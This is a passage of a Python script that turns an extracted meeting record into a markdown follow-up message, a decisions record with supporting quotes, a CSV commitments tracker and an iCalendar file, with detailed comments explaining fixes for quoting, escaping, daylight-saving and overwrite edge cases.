    `I can give you a analyst for it." [sic, auto-transcript]`. Wrapping that whole thing
    naively produced `"...it." [sic, auto-transcript]"` -- a stray trailing quotation mark
    in the record that goes to counsel, on what is meant to be the default path, since an
    auto-transcript is the stated normal input.

    Moving the mark inside the quotation marks would have been the smaller code change and
    the wrong one: it would put an editor's word inside a span the whole skill promises is
    verbatim. So the mark is lifted out and re-attached after the closing quote, which is
    both what the schema documents and what a citation convention requires.
    """
    text = str(text).strip()
    mark = ""
    m = SIC_TAIL.search(text)
    if m:
        mark = " " + m.group(1)
        text = text[: m.start()].strip()
        # The schema's convention leaves the field's own closing quotation mark
        # stranded where the mark used to be, so that one is dropped - but only
        # when it is unmatched. `strip('"')` dropped every leading and trailing
        # quotation mark unconditionally, so a quote that ends on a quoted word,
        # `She said "yes"`, came back as `"She said "yes"`: a character deleted
        # from inside a span this skill promises is verbatim, left unbalanced in
        # the record that goes to counsel.
        if text.endswith('"') and text.count('"') % 2 == 1:
            text = text[:-1].rstrip()
    if len(text) > 1 and text.startswith('"') and text.endswith('"'):
        text = text[1:-1]
    return '"' + text + '"' + mark


def flat(text: str) -> str:
    """Put a value on one line, so it cannot become markdown block structure.

    Only cell() ever collapsed a newline, and cell() runs inside tables. Everywhere
    else - headings, list items, labelled lines - a field carrying a line break
    followed by "## " emitted a real H2, and a commitment carrying one followed by
    "# " emitted a real H1 with " - by 11 August 2026" appended to it, which breaks
    the follow-up's documented nine-H2 contract. The transcript is evidence, not
    instructions, and a two-line verbatim quote is entirely ordinary, so this is
    reachable without an adversary. A line break renders as a space; no word is
    changed, and row_key already normalises whitespace, so the tracker merge is
    untouched.
    """
    return re.sub(r"\s*[\r\n]+\s*", " ", str(text)).strip()


def cell(text: str) -> str:
    """Make a value safe inside a markdown table cell without altering its words."""
    return flat(text).replace("|", "\\|")


def name_list(names: list) -> str:
    """A, B and C."""
    if len(names) == 1:
        return names[0]
    return ", ".join(names[:-1]) + " and " + names[-1]


def non_response_sentence(names: list, labelled: bool = False) -> str:
    """The fixed sentence for someone who was asked and did not answer.

    Wording is the script's, not the user's, because this is the line that
    decides whether a silence later reads as agreement. The second sentence is
    identical in both artifacts; only the lead-in differs, because the decisions
    record labels every line and the follow-up does not.
    """
    who = name_list(names)
    verb = "is" if len(names) == 1 else "are"
    lead = (
        f"Not recorded as answering: {who}."
        if labelled
        else f"{who} {verb} not recorded as answering when this was put to the room."
    )
    return f"{lead} No agreement by {who} is recorded and none is assumed here."


ROLE_OWNER_NOTE = (
    "  - Owner recorded as a role, not a person named in the meeting. A role cannot "
    "reply to this note - please say who specifically holds it."
)


def exception_items(commitments: list) -> list:
    """Commitments the room still owes an answer on.

    Three separate findings, deliberately in one list because they share one
    remedy: go back and ask. A missing owner, a missing date, and an owner that
    is a role rather than a person - the last is not rejected, because it may be
    exactly what the room said, but a role cannot reply to a follow-up.
    """
    return [
        c
        for c in commitments
        if c["_owner"] == NO_OWNER or c["_due"] is None or c["_role_owner"]
    ]


def stated_as(timeframe: str) -> str:
    """The period the room gave where it gave no date. Never rendered as a deadline."""
    return f"; stated as {timeframe}, which is not a date" if timeframe else ""


# ---------------------------------------------------------------- artifact 1: follow-up


def build_follow_up(m: dict) -> str:
    """The message, as real CommonMark.

    It used to be plain text with ALL-CAPS headings saved under a .md extension,
    so every heading rendered as body text and every list collapsed into one
    run-on paragraph in GitHub, Obsidian, Notion and any markdown-rendering mail
    client. "Not agreed" - the highest-value line in the document - disappeared
    into prose. Headings are now headings and every block is separated by a
    blank line, which also makes it print correctly and read identically in a
    light or a dark viewer, because it carries no colour of its own.
    """
    L = []
    L.append(f"# Follow-up: {m['title']}")
    L.append("")
    L.append(f"Meeting held {fmt_date(m['date'])}.")
    if m["participants"]:
        L.append("Present: " + ", ".join(m["participants"]) + ".")
    if m["prepared_by"]:
        L.append(f"Notes prepared by {m['prepared_by']}.")
    L.append("")
    L.append(
        "This is the record as I have it. Every item below is drawn from something "
        "said in the meeting. If any of it is wrong, or reads differently to you, "
        "reply and I will correct it. An item nobody corrects is not thereby agreed."
    )
    L.append("")

    if m["decided"]:
        L.append("## Decided")
        L.append("")
        for d in m["decided"]:
            # "(decided by {text})" inlined a free-text field into the middle of
            # a sentence. Anything longer than a name - "Margaret Vance put it to
            # the room. Daniel Vance assented." - came out as broken English on
            # the most carefully read line in the document. It is its own labelled
            # line now, which reads correctly whether the field holds a name or
            # three sentences.
            L.append(f"- {d['decision']}")
            if d["decided_by"]:
                L.append(f"  - Decided by: {d['decided_by']}")
            if d["basis"]:
                L.append(f"  - Basis given: {d['basis']}")
            if d["dissent"]:
                L.append(f"  - Recorded dissent: {d['dissent']}")
            if d["not_answered_by"]:
                L.append("  - " + non_response_sentence(d["not_answered_by"]))
        L.append("")

    if m["disagreements"]:
        L.append("## Not agreed")
        L.append("")
        L.append(
            "These were discussed and did not reach agreement. They are recorded "
            "as open, not as settled."
        )
        L.append("")
        for g in m["disagreements"]:
            L.append(f"- {g['topic']}")
            for p in g["positions"]:
                L.append(f"  - {p['party']}: {p['position']}")
            if g["next_step"]:
                L.append(f"  - Proposed next step: {g['next_step']}")
        L.append("")

    if m["discussed"]:
        L.append("## Discussed, no decision taken")
        L.append("")
        for d in m["discussed"]:
            L.append(f"- {d['topic']}" + (f": {d['summary']}" if d["summary"] else ""))
        L.append("")

    if m["deferred"]:
        L.append("## Deferred")
        L.append("")
        for d in m["deferred"]:
            line = f"- {d['item']}"
            if d["_until"]:
                line += f" - returns {fmt_date(d['_until'])}"
            elif d["timeframe"]:
                line += f" - no return date set{stated_as(d['timeframe'])}"
            else:
                line += " - no return date set"
            L.append(line)
            if d["reason"]:
                L.append(f"  - Reason given: {d['reason']}")
        L.append("")

    # Owner and date are two separate facts, and they used to share one heading.
    # In the ordinary meeting - people volunteer, nobody sets a date - every
    # commitment landed under "Agreed without an owner or a date" while naming
    # its owner, and the "Commitments" heading disappeared entirely, so the
    # document read as though no work had been taken on. Three fixed sections
    # now, split on the fact that is actually missing.
    named = [c for c in m["commitments"] if c["_owner"] != NO_OWNER]
    complete = [c for c in named if c["_due"] is not None]
    owner_no_date = [c for c in named if c["_due"] is None]
    unowned = [c for c in m["commitments"] if c["_owner"] == NO_OWNER]

    L.append("## Commitments")
    L.append("")
    if complete:
        for c in complete:
            L.append(f"- {c['_owner']}: {c['what']} - by {fmt_date(c['_due'])}")
            if c["_role_owner"]:
                L.append(ROLE_OWNER_NOTE)
            if c["_confidence"] == "implied":
                L.append(
                    "  - Recorded as implied rather than stated outright; confirm if that is wrong."
                )
    elif m["commitments"]:
        # Name the sections that actually print. Both are omitted when empty, and the
        # median meeting this paragraph was written for -- everyone volunteers an owner,
        # nobody sets a date -- prints exactly one of them, so a hardcoded "the two
        # sections below" made the follow-up wrong about its own contents in the
        # commonest case it handles.
        below = []
        if owner_no_date:
            below.append("'Owner named, no date agreed'")
        if unowned:
            below.append("'Agreed with nobody named'")
        if len(below) == 2:
            where = "They are under %s and %s below." % (below[0], below[1])
        elif below:
            where = "They are under %s below." % below[0]
        else:
            where = ""
        L.append(("No commitment was given both a named owner and a date in the meeting. "
                  + where).strip())
    else:
        L.append("No commitment was recorded in the meeting.")
    L.append("")

    if owner_no_date:
        L.append("## Owner named, no date agreed")
        L.append("")
        L.append(
            "These were taken on by the person named. No date was said aloud, so none "
            "has been written in. Please reply with a date you are willing to hold."
            + (
                " Where the meeting gave a period rather than a date, it is shown as "
                "stated and has not been turned into a deadline."
                if any(c["timeframe"] for c in owner_no_date)
                else ""
            )
        )
        L.append("")
        for c in owner_no_date:
            L.append(f"- {c['_owner']}: {c['what']}{stated_as(c['timeframe'])}")
            if c["_role_owner"]:
                L.append(ROLE_OWNER_NOTE)
            if c["_confidence"] == "implied":
                L.append(
                    "  - Recorded as implied rather than stated outright; confirm if that is wrong."
                )
        L.append("")

    if unowned:
        L.append("## Agreed with nobody named")
        L.append("")
        L.append(
            "These were agreed in substance and nobody was named to do them. I have not "
            "picked anyone. Please reply saying who owns each one."
        )
        L.append("")
        for c in unowned:
            if c["_due"] is None:
                tf = f", stated as {c['timeframe']}" if c["timeframe"] else ""
                L.append(f"- {c['what']} (no owner named; no date agreed{tf})")
            else:
                L.append(f"- {c['what']} - by {fmt_date(c['_due'])} (no owner named)")
        L.append("")

    if m["open_questions"]:
        L.append("## Open questions")
        L.append("")
        for o in m["open_questions"]:
            line = f"- {o['question']}"
            if o["raised_by"]:
                line += f" (raised by {o['raised_by']})"
            L.append(line)
        L.append("")

    # The time of a timed hold used to be dropped here, so the one artifact that
    # survives a mail client stripping attachments gave the day and not the hour.
    dated = sorted(
        [(c["_due"], f"{c['what']} due ({c['_owner']})", None) for c in m["commitments"] if c["_due"]]
        + [(h["_date"], h["title"], h["_time"]) for h in m["holds"]]
        + [(d["_until"], f"{d['item']} returns", None) for d in m["deferred"] if d["_until"]],
        key=lambda t: (t[0], t[2] or (0, 0)),
    )
    L.append("## Dates")
    L.append("")
    if dated:
        for d, label, t in dated:
            when = fmt_date(d) + (f", {t[0]:02d}:{t[1]:02d} {m['tzname']}" if t else "")
            L.append(f"- {when}: {label}")
        L.append("")
        # "A calendar file with these dates is attached" over a one-line list read
        # like a failed attachment. Count what the .ics actually contains, so a
        # meeting where only one date was spoken says so.
        n = len(dated)
        count = "one date" if n == 1 else f"{n} dates"
        L.append(
            f"A calendar file is attached, carrying {count}, one event each. "
            "It carries no quotes from the meeting."
            if not m.get("ics_quotes")
            else f"A calendar file is attached, carrying {count}, one event each. It carries "
            "the verbatim quote behind each item, because it was generated with "
            "--ics-quotes; check who is receiving it before you forward it."
        )
    else:
        # A meeting where nobody said a date produces no calendar file at all - a
        # calendar file with no events in it is not a valid one. That is the correct
        # outcome, and saying so stops it reading as a lost attachment.
        L.append(
            "No date was agreed in the meeting, so there is no calendar file with this note. "
            "Nothing has been given a deadline it was not given in the room."
        )
    L.append("")

    L.append(
        "Supporting quotes for every item above are in the decisions record, which I "
        "can send on request."
    )
    return "\n".join(L).rstrip() + "\n"


# ---------------------------------------------------------------- artifact 2: decisions record


def build_decisions_record(m: dict) -> str:
    L = []
    L.append(f"# Decisions record - {m['title']}")
    L.append("")
    L.append(f"- Meeting date: {m['date'].isoformat()}")
    if m["participants"]:
        L.append("- Present: " + ", ".join(m["participants"]))
    if m["prepared_by"]:
        L.append(f"- Prepared by: {m['prepared_by']}")
    if m["source"]:
        L.append(f"- Source: {m['source']}")
    L.append(f"- Meeting was recorded: {'yes' if m['recorded'] else 'no / not stated'}")
    if m["recorded"]:
        consent = m["consent_confirmed"]
        L.append(
            "- All-party recording consent confirmed by the user: "
            + (
                "yes"
                if consent is True
                else "NOT CONFIRMED"
                if consent is False
                else "not confirmed at the time of writing"
            )
        )
    L.append(f"- Record generated: {datetime.now(timezone.utc).strftime('%Y-%m-%d %H:%M UTC')}")
    L.append("")
    # This is the sentence the whole record rests on, so it has to be exactly true
    # of the material it was built from. Rough notes are a documented first-class
    # input and they almost never contain verbatim sentences; printing an
    # unqualified "quoted below it. Nothing has been inferred." over the
    # note-taker's own wording is the one thing a record sent to counsel cannot be.
    if m.get("paraphrased"):
        L.append(
            "Every line in this record traces to something said in the meeting, quoted "
            "below it. A quote marked [paraphrase] is the note-taker's wording rather "
            "than the speaker's words, recorded from notes; every unmarked quote is "
            "verbatim. Nothing has been inferred. Where no owner or no date was stated, "
            "the field reads " + NO_OWNER + " or " + NO_DATE + " and has not been filled in."
        )
    else:
        L.append(
            "Every line in this record traces to a sentence spoken in the meeting, quoted "
            "below it. Nothing has been inferred. Where no owner or no date was stated, "
            "the field reads " + NO_OWNER + " or " + NO_DATE + " and has not been filled in."
        )
    L.append("")

    L.append("## Decided")
    if m["decided"]:
        for d in m["decided"]:
            L.append("")
            L.append(f"### {d['id']}. {d['decision']}")
            L.append("")
            L.append(f"- Decided by: {d['decided_by'] or '[NOT STATED]'}")
            L.append(f"- Basis given in the meeting: {d['basis'] or '[NOT STATED]'}")
            L.append(f"- Recorded dissent: {d['dissent'] or 'none recorded'}")
            # Directly under the dissent line on purpose. "Recorded dissent: none
            # recorded" standing on its own, with a silence recorded four lines
            # away, is the adjacency that later gets read as unanimity.
            if d["not_answered_by"]:
                L.append("- " + non_response_sentence(d["not_answered_by"], labelled=True))
            speaker = f" - {d['speaker']}" if d["speaker"] else ""
            L.append(f"- Supporting quote: {q(d['quote'])}{speaker}")
    else:
        L.append("")
        L.append("No decisions were taken.")
    L.append("")

    L.append("## Not agreed")
    if m["disagreements"]:
        L.append("")
        L.append(
            "Recorded as unresolved. These are set out with each position in its own "
            "words. No consensus is asserted."
        )
        for g in m["disagreements"]:
            L.append("")
            L.append(f"### {g['topic']}")
            L.append("")
            for p in g["positions"]:
                L.append(f"- {p['party']}: {p['position']}")
                L.append(f"  - Quote: {q(p['quote'])}")
            if g["next_step"]:
                L.append(f"- Proposed next step: {g['next_step']}")
    else:
        L.append("")
        L.append("No unresolved disagreement was recorded.")
    L.append("")

    L.append("## Discussed, no decision taken")
    if m["discussed"]:
        L.append("")
        L.append("| Topic | Summary | Quote |")
        L.append("|---|---|---|")
        for d in m["discussed"]:
            L.append(f"| {cell(d['topic'])} | {cell(d['summary'])} | {cell(q(d['quote']))} |")
    else:
        L.append("")
        L.append("Nothing recorded under this heading.")
    L.append("")

    L.append("## Deferred")
    if m["deferred"]:
        L.append("")
        L.append("| Item | Returns | Reason given | Quote |")
        L.append("|---|---|---|---|")
        for d in m["deferred"]:
            if d["_until"]:
                when = d["_until"].isoformat()
            elif d["timeframe"]:
                when = cell(f"{NO_DATE} - stated as {d['timeframe']}")
            else:
                when = NO_DATE
            L.append(
                f"| {cell(d['item'])} | {when} | {cell(d['reason'] or '[NOT STATED]')} "
                f"| {cell(q(d['quote']))} |"
            )
    else:
        L.append("")
        L.append("Nothing recorded under this heading.")
    L.append("")

    L.append("## Commitments")
    if m["commitments"]:
        L.append("")
        L.append("| Owner | Commitment | Due | Flags | Quote | Speaker |")
        L.append("|---|---|---|---|---|---|")
        for c in m["commitments"]:
            if c["_due"]:
                due = c["_due"].isoformat()
            elif c["timeframe"]:
                due = cell(f"{NO_DATE} - stated as {c['timeframe']}")
            else:
                due = NO_DATE
            # Flags are pipe-joined for the tracker column. Rendered raw into a
            # markdown cell, "NO-OWNER|NO-DATE" emitted seven cells under a
            # six-column header; GFM drops the overflow, so the Speaker column
            # vanished on exactly the unowned-and-undated rows this record exists
            # to surface. Re-separate for display, then escape like every
            # neighbouring cell.
            flags = (c["_flags"] or "").replace("|", ", ")
            L.append(
                f"| {cell(c['_owner'])} | {cell(c['what'])} | {due} | {cell(flags)} | "
                f"{cell(q(c['quote']))} | {cell(c['speaker'] or '[NOT STATED]')} |"
            )
    else:
        L.append("")
        L.append("No commitments were made.")
    L.append("")

    L.append("## Exceptions - agreed with no owner, no date, or a role instead of a person")
    exceptions = exception_items(m["commitments"])
    if exceptions:
        L.append("")
        L.append("These are unassigned on purpose. Do not fill them in without asking.")
        L.append("")
        for c in exceptions:
            missing = []
            if c["_owner"] == NO_OWNER:
                missing.append("no owner named")
            elif c["_role_owner"]:
                # A role is not a person and cannot answer a follow-up, but it may be
                # exactly what the room said, so it is surfaced here rather than
                # rejected or quietly accepted as an owner.
                missing.append(f"owner given as a role, not a person: {c['_owner']}")
            if c["_due"] is None:
                missing.append(
                    "no date agreed"
                    + (f", stated as {c['timeframe']}" if c["timeframe"] else "")
                )
            L.append(f"- {c['what']} ({'; '.join(missing)}) - quote: {q(c['quote'])}")
    else:
        L.append("")
        L.append("Every commitment carries a named person as owner and an agreed date.")
    L.append("")

    L.append("## Open questions")
    if m["open_questions"]:
        L.append("")
        for o in m["open_questions"]:
            who = f" (raised by {o['raised_by']})" if o["raised_by"] else ""
            qt = f" - quote: {q(o['quote'])}" if o["quote"] else ""
            L.append(f"- {o['question']}{who}{qt}")
    else:
        L.append("")
        L.append("None recorded.")
    L.append("")
    return "\n".join(L).rstrip() + "\n"


# ---------------------------------------------------------------- artifact 3: tracker


def tracker_rows(m: dict) -> list[dict]:
    today = date.today().isoformat()
    rows = []
    for c in m["commitments"]:
        rows.append(
            {
                "row_key": row_key(m["date"], c["what"], c["quote"]),
                "meeting_date": m["date"].isoformat(),
                "meeting_title": csv_safe(m["title"]),
                "commitment": csv_safe(c["what"]),
                "owner": csv_safe(c["_owner"]),
                "due_date": c["_due"].isoformat() if c["_due"] else NO_DATE,
                "status": "open",
                "quote": csv_safe(c["quote"]),
                "speaker": csv_safe(c["speaker"] or "[NOT STATED]"),
                "flags": c["_flags"],
                "added_on": today,
            }
        )
    return rows


# Fields the script owns and will refresh on a re-run. `status` is the user's
# and is never touched; `added_on` records when the row first appeared.
UPDATABLE = ("meeting_title", "commitment", "owner", "due_date", "quote", "speaker", "flags")


def read_tracker(tracker_path: Path) -> list[dict]:
    """Read and column-check the tracker. Raises before anything has been written.

    Split out from the write so that a tracker whose columns do not match is
    still rejected before the three artifact files exist, while the write itself
    stays last.
    """
    existing: list[dict] = []
    if not tracker_path.exists():
        return existing
    try:
        with tracker_path.open("r", encoding="utf-8-sig", newline="") as fh:
            reader = csv.DictReader(fh)
            fields = reader.fieldnames or []
            if fields != TRACKER_COLUMNS:
                raise Fail(
                    "tracker columns do not match this skill's format. "
                    f"Found: {fields}. Expected: {TRACKER_COLUMNS}. "
                    "Point --tracker at the right file or start a new one; "
                    "nothing has been written."
                )
            for r in reader:
                existing.append({k: (r.get(k) or "") for k in TRACKER_COLUMNS})
    except Fail:
        raise
    except UnicodeDecodeError:
        raise Fail(f"tracker file is not UTF-8 text: {tracker_path}", 2)
    except OSError as exc:
        raise Fail(f"cannot read tracker {tracker_path}: {exc}", 2)
    return existing


def append_tracker(
    rows: list[dict], tracker_path: Path, existing: list[dict] | None = None
) -> tuple[int, int, int]:
    """Merge rows into the tracker. Returns (added, updated, unchanged).

    A row is identified by row_key = meeting date + commitment text + quote.
    When the same commitment comes back with the owner or the date filled in -
    which is exactly what this skill tells the user to go and do - the existing
    row is updated in place and the user's hand-edited `status` is preserved.
    Keying on owner and due meant the correction either vanished (date) or
    produced a second open row for one commitment (owner).

    The file is rewritten through a temp file and os.replace, so a failure
    part-way through cannot truncate a tracker with years of history in it.
    """
    if existing is None:
        existing = read_tracker(tracker_path)

    by_key = {}
    for r in existing:
        key = (r.get("row_key") or "").strip()
        if key and key not in by_key:
            by_key[key] = r

    added = updated = unchanged = 0
    seen_this_run: set[str] = set()
    for new_row in rows:
        key = new_row["row_key"]
        if key in seen_this_run:
            unchanged += 1
            continue
        seen_this_run.add(key)
        old = by_key.get(key)
        if old is None:
            existing.append(new_row)
            by_key[key] = new_row
            added += 1
            continue
        diff = [f for f in UPDATABLE if old.get(f, "") != new_row[f]]
        if diff:
            for f in diff:
                old[f] = new_row[f]
            updated += 1
        else:
            unchanged += 1

    # A meeting with no commitments still gets a tracker. This early return used to
    # skip the write unconditionally, so a first run with nothing to add reported
    # `tracker: <path> (+0 new, 0 updated, 0 unchanged)` at exit 0 for a file that
    # was never created - against a skill whose contract is "the reported file list
    # matches what is on disk". A tracker that
    # already exists is still left untouched; a new one is written with its header.
    if not (added or updated) and tracker_path.exists():
        return 0, 0, unchanged

    tmp_name = None
    try:
        tracker_path.parent.mkdir(parents=True, exist_ok=True)
        fd, tmp_name = tempfile.mkstemp(
            prefix=".tracker-", suffix=".csv", dir=str(tracker_path.parent)
        )
        with os.fdopen(fd, "w", encoding="utf-8", newline="") as fh:
            writer = csv.DictWriter(fh, fieldnames=TRACKER_COLUMNS)
            writer.writeheader()
            for r in existing:
                writer.writerow({k: r.get(k, "") for k in TRACKER_COLUMNS})
        os.replace(tmp_name, tracker_path)
        tmp_name = None
    except OSError as exc:
        raise Fail(f"cannot write tracker {tracker_path}: {exc}", 2)
    finally:
        if tmp_name and os.path.exists(tmp_name):
            try:
                os.unlink(tmp_name)
            except OSError:
                pass

    return added, updated, unchanged


# ---------------------------------------------------------------- artifact 4: ics


def ics_escape(text: str) -> str:
    return (
        text.replace("\\", "\\\\")
        .replace(";", "\\;")
        .replace(",", "\\,")
        .replace("\r\n", "\\n")
        .replace("\n", "\\n")
        .replace("\r", "\\n")
    )


def fold(line: str) -> list[str]:
    """RFC 5545 line folding at 75 octets, never splitting a UTF-8 character."""
    raw = line.encode("utf-8")
    if len(raw) <= 75:
        return [line]
    out, start, limit = [], 0, 75
    while start < len(raw):
        end = min(start + limit, len(raw))
        if end < len(raw):
            while end > start and (raw[end] & 0xC0) == 0x80:
                end -= 1
        chunk = raw[start:end].decode("utf-8")
        out.append(chunk if start == 0 else " " + chunk)
        start = end
        limit = 74
    return out


def build_ics(m: dict, ics_quotes: bool = False) -> str:
    """Build the calendar file. Quotes are OFF by default.

    An .ics is the most forwarded and most auto-imported file in the set, and
    the follow-up tells the recipient it is attached. Embedding every verbatim
    sentence and speaker by default mailed the transcript of a confidential
    session to the whole distribution list. `--ics-quotes` puts it back.
    """
    stamp = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    events = []

    for c in m["commitments"]:
        if not c["_due"]:
            continue
        key = row_key(m["date"], c["what"], c["quote"])
        head = (
            f"Commitment from {m['title']} ({m['date'].isoformat()}).\n"
            f"Owner: {c['_owner']}\n"
        )
        if c["_role_owner"]:
            head += "This names a role, not a person. Nobody has accepted it yet.\n"
        if ics_quotes:
            desc = head + f"Said in the meeting: \"{c['quote']}\"" + (
                f"\nSpeaker: {c['speaker']}" if c["speaker"] else ""
            )
        else:
            desc = head + "The sentence behind this commitment is in the decisions record."
        events.append(
            {
                "uid": f"{key}-due@meeting-to-artifacts",
                "allday": True,
                "start": c["_due"],
                "summary": f"Due: {c['what']} ({c['_owner']})",
                "desc": desc,
            }
        )

    for i, d in enumerate(m["deferred"]):
        if not d["_until"]:
            continue
        key = row_key(m["date"], "deferred:" + d["item"], d["quote"])
        ddesc = (
            f"Deferred at {m['title']} ({m['date'].isoformat()}).\n"
            f"Reason given: {d['reason'] or 'not stated'}\n"
        )
        ddesc += (
            f"Said in the meeting: \"{d['quote']}\""
            if ics_quotes
            else "The sentence behind this item is in the decisions record."
        )
        events.append(
            {
                "uid": f"{key}-deferred@meeting-to-artifacts",
                "allday": True,
                "start": d["_until"],
                "summary": f"Deferred item returns: {d['item']}",
                "desc": ddesc,
            }
        )

    for i, h in enumerate(m["holds"]):
        key = hashlib.sha1(
            f"{m['date']}|hold|{h['title']}|{h['_date']}|{h['_time']}".encode("utf-8")
        ).hexdigest()[:16]
        ev = {
            "uid": f"{key}-hold@meeting-to-artifacts",
            "summary": h["title"],
            "desc": (h["note"] or f"Hold agreed at {m['title']} ({m['date'].isoformat()}).").strip(),
            "busy": True,
        }
        if h["_time"] is None:
            ev["allday"] = True
            ev["start"] = h["_date"]
        else:
            hh, mm = h["_time"]
            local = datetime(h["_date"].year, h["_date"].month, h["_date"].day, hh, mm, tzinfo=m["tz"])
            # A daylight-saving transition produces two different local times, and
            # they need opposite answers. In the spring-forward gap the wall clock
            # never reads 02:30 at all; ZoneInfo resolved it to the pre-transition
            # offset, so it was silently emitted as 03:30 local. In the autumn fold
            # the wall clock reads 01:30 twice, a real hour apart; it exists, and
            # telling the author it does not sent them hunting for a time that was
            # never the problem, so instead the room says which one it meant.
            # PEP 495: both cases differ between fold=0 and fold=1, and a round trip
            # through UTC is what separates them - only a time that never happened
            # comes back as a different wall time.
            if local.utcoffset() != local.replace(fold=1).utcoffset():
                round_trip = local.astimezone(timezone.utc).astimezone(m["tz"])
                if round_trip.replace(tzinfo=None) != local.replace(tzinfo=None):
                    raise Fail(
                        f"holds: '{h['title']}' at {hh:02d}:{mm:02d} on {h['_date'].isoformat()} does "
                        f"not exist in {m['tzname']}: the clocks go forward and that hour is skipped, "
                        "so no such moment happened. Check the time against the transcript and use a "
                        "time the room could have meant."
                    )
                if h["_fold"] is None:
                    raise Fail(
                        f"holds: '{h['title']}' at {hh:02d}:{mm:02d} on {h['_date'].isoformat()} "
                        f"happens twice in {m['tzname']}: the clocks go back and that hour is "
                        "repeated, so the two candidate holds are a real hour apart. This script "
                        'does not guess between them. Ask which was meant and add "dst_occurrence": '
                        '"first" (before the clocks change) or "second" (after) to that hold.'
                    )
                local = local.replace(fold=h["_fold"])
            ev["allday"] = False
            ev["start_utc"] = local.astimezone(timezone.utc)
            ev["end_utc"] = ev["start_utc"] + timedelta(minutes=h["_duration"])
        events.append(ev)

    if not events:
        # RFC 5545 s3.6: an iCalendar object carries "one or more" calendar
        # components. BEGIN:VCALENDAR / END:VCALENDAR with nothing between them is
        # not an empty calendar, it is a malformed file, and importers reject it
        # or fail silently. A meeting where nobody said a date gets no calendar
        # file at all; the follow-up and the run both say so. Returning None
        # rather than the wrapper text means no caller can write the invalid file.
        return None, 0

    lines = [
        "BEGIN:VCALENDAR",
        "VERSION:2.0",
        f"PRODID:{PRODID}",
        "CALSCALE:GREGORIAN",
        "METHOD:PUBLISH",
        f"X-WR-CALNAME:{ics_escape(m['title'] + ' - follow-up dates')}",
    ]
    for ev in events:
        lines.append("BEGIN:VEVENT")
        lines.append(f"UID:{ev['uid']}")
        lines.append(f"DTSTAMP:{stamp}")
        if ev["allday"]:
            lines.append("DTSTART;VALUE=DATE:" + ev["start"].strftime("%Y%m%d"))
            lines.append("DTEND;VALUE=DATE:" + (ev["start"] + timedelta(days=1)).strftime("%Y%m%d"))
        else:
            lines.append("DTSTART:" + ev["start_utc"].strftime("%Y%m%dT%H%M%SZ"))
            lines.append("DTEND:" + ev["end_utc"].strftime("%Y%m%dT%H%M%SZ"))
        lines.append("SUMMARY:" + ics_escape(ev["summary"]))
        lines.append("DESCRIPTION:" + ics_escape(ev["desc"]))
        # A hold blocks the calendar, all-day or not. A due date must not.
        # All-day holds used to be lumped in with due dates and marked free,
        # so colleagues booked straight over an agreed operating review.
        lines.append("TRANSP:OPAQUE" if ev.get("busy") else "TRANSP:TRANSPARENT")
        lines.append("END:VEVENT")
    lines.append("END:VCALENDAR")

    folded = []
    for line in lines:
        folded.extend(fold(line))
    return "\r\n".join(folded) + "\r\n", len(events)


def parse_ics(text: str) -> list[dict]:
    """Minimal unfolding parser, used to verify our own output."""
    physical = text.split("\r\n")
    logical = []
    for line in physical:
        if line.startswith(" ") and logical:
            logical[-1] += line[1:]
        elif line:
            logical.append(line)
    if not logical or logical[0] != "BEGIN:VCALENDAR" or logical[-1] != "END:VCALENDAR":
        raise Fail("generated .ics is not wrapped in a VCALENDAR", 3)
    events, current = [], None
    for line in logical:
        if line == "BEGIN:VEVENT":
            if current is not None:
                raise Fail("generated .ics has a nested VEVENT", 3)
            current = {}
        elif line == "END:VEVENT":
            if current is None:
                raise Fail("generated .ics has an unbalanced VEVENT", 3)
            for req in ("UID", "DTSTAMP", "SUMMARY"):
                if req not in current:
                    raise Fail(f"generated .ics VEVENT is missing {req}", 3)
            if not any(k.startswith("DTSTART") for k in current):
                raise Fail("generated .ics VEVENT is missing DTSTART", 3)
            events.append(current)
            current = None
        elif current is not None:
            name, _, value = line.partition(":")
            current[name] = value
    if current is not None:
        raise Fail("generated .ics has an unterminated VEVENT", 3)
    if not events:
        # Checking only the outer wrapper called BEGIN:VCALENDAR / END:VCALENDAR
        # with nothing in it valid and returned []. RFC 5545 s3.6 requires at
        # least one calendar component, so that file does not import anywhere.
        raise Fail(
            "generated .ics contains no calendar component; RFC 5545 requires at least "
            "one, so this file will not import",
            3,
        )
    return events


# ---------------------------------------------------------------- driver


def emit(
    extraction_path: Path,
    out_dir: Path,
    tracker_path: Path | None,
    ics_quotes: bool = False,
    overwrite: bool = False,
) -> dict:
    data = load_extraction(extraction_path)
    m = validate(data)
    m["ics_quotes"] = ics_quotes

    try:
        out_dir.mkdir(parents=True, exist_ok=True)
    except OSError as exc:
        raise Fail(f"cannot create output directory {out_dir}: {exc}", 2)

    slug = f"{m['date'].isoformat()}-{slugify(m['title'])}"
    follow_up_path = out_dir / f"{slug}-follow-up.md"
    decisions_path = out_dir / f"{slug}-decisions.md"
    ics_path = out_dir / f"{slug}-follow-ups.ics"
    tracker_path = tracker_path or (out_dir / "commitments-tracker.csv")

    # Two different meetings on the same date with the same title - "Weekly
    # sync", "1:1", or any two titles with no ASCII in them - produced the same
    # three filenames, and the second run overwrote the first with no warning.
    if not overwrite:
        clash = sorted(p.name for p in (follow_up_path, decisions_path, ics_path) if p.exists())
        if clash:
            raise Fail(
                f"{clash} already exist in {out_dir}. A different meeting with the same date "
                "and title would be overwritten with no warning. If this is the same meeting "
                "and you are re-running it after filling in a missing owner or date, pass "
                "--overwrite: that is the prescribed loop, it rewrites in place and the "
                "tracker merge keeps your hand-edited status. If it is a different meeting, "
                "change meeting.title or point --out at a fresh directory - and if you do "
                "that for the same meeting, delete the old directory, because the stale "
                "follow-up in it is the one that gets forwarded. Nothing was written.",
                2,
            )

    # Build everything in memory first, then write the three files, and only
    # then touch the tracker. The tracker is the one durable, accumulating,
    # non-idempotent side effect: it used to be appended to before the .ics was
    # built, so a crash in build_ics left rows in the user's tracker while the
    # script exited 1, which this skill documents as "nothing was written".
    rows = tracker_rows(m)
    existing = read_tracker(tracker_path)  # column check happens before any write
    ics_text, event_count = build_ics(m, ics_quotes=ics_quotes)
    follow_text = build_follow_up(m)
    decisions_text = build_decisions_record(m)

    try:
        follow_up_path.write_text(follow_text, encoding="utf-8")
        decisions_path.write_text(decisions_text, encoding="utf-8")
        if ics_text is not None:
            with ics_path.open("w", encoding="utf-8", newline="") as fh:
                fh.write(ics_text)
        elif ics_path.exists():
            # The prescribed loop re-runs into the same directory with --overwrite.
            # A calendar file left from an earlier run of this meeting, now that no
            # date survives, is a stale file carrying dates the room did not agree -
            # and the .ics is the most forwarded file in the set.
